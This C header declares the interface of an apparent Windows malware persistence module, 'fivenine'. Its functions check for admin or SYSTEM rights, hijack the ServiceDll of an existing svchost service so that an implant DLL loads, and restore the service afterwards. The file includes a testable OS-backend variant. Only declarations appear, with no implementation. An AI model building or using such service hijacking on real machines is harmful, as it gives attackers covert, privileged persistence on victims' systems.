#ifndef FIVENINE_H
#define FIVENINE_H

#include <stdbool.h>
#include <stddef.h>

#include "fivenine_os.h"

/** Persistence module status codes. */
typedef enum fivenine_status_e {
    FIVENINE_OK = 0,
    FIVENINE_ERR_PARAM = -1,
    FIVENINE_ERR_NO_CANDIDAT = -2,
    FIVENINE_ERR_BACKUP = -3,
    FIVENINE_ERR_MODIFY = -4,
    FIVENINE_ERR_START = -5,
    FIVENINE_ERR_NO_STATE = -6,
    FIVENINE_ERR_NOT_ADMIN = -100,
    FIVENINE_ERR_NO_SCM = -101
} fivenine_status_e;

/**
 * @brief Check whether the process has elevated admin or SYSTEM rights.
 *
 * @return true if service modification is possible.
 */
bool fivenine_has_elevated_rights(void);

/**
 * @brief Hijack the ServiceDll of an existing svchost service (real OS).
 *
 * @param[in]  dll_path Implant DLL path.
 * @param[out] info_out Status message buffer (non-NULL).
 * @param[in]  info_len Buffer size.
 *
 * @return FIVENINE_OK or an error code.
 */
fivenine_status_e fivenine_svc_install(const char *dll_path, char *info_out, size_t info_len);

/**
 * @brief Restore the hijacked service and delete the backup (real OS).
 *
 * @param[out] info_out Status message buffer.
 * @param[in]  info_len Buffer size.
 *
 * @return FIVENINE_OK or an error code.
 */
fivenine_status_e fivenine_svc_uninstall(char *info_out, size_t info_len);

/**
 * @brief Hijack a service using a supplied OS backend (testable on host).
 *
 * Identical logic to fivenine_svc_install, but every platform call goes
 * through ops. Used by the Windows wrapper and by the host test suite.
 *
 * @param[in]  ops      OS backend (non-NULL).
 * @param[in]  dll_path Implant DLL path.
 * @param[out] info_out Status message buffer.
 * @param[in]  info_len Buffer size.
 *
 * @return FIVENINE_OK or an error code.
 */
fivenine_status_e fivenine_svc_install_ops(const fvn_os_ops_s *ops, const char *dll_path,
                                           char *info_out, size_t info_len);

/**
 * @brief Restore a hijacked service using a supplied OS backend.
 *
 * @param[in]  ops      OS backend (non-NULL).
 * @param[out] info_out Status message buffer.
 * @param[in]  info_len Buffer size.
 *
 * @return FIVENINE_OK or an error code.
 */
fivenine_status_e fivenine_svc_uninstall_ops(const fvn_os_ops_s *ops, char *info_out,
                                             size_t info_len);

#endif /* FIVENINE_H */
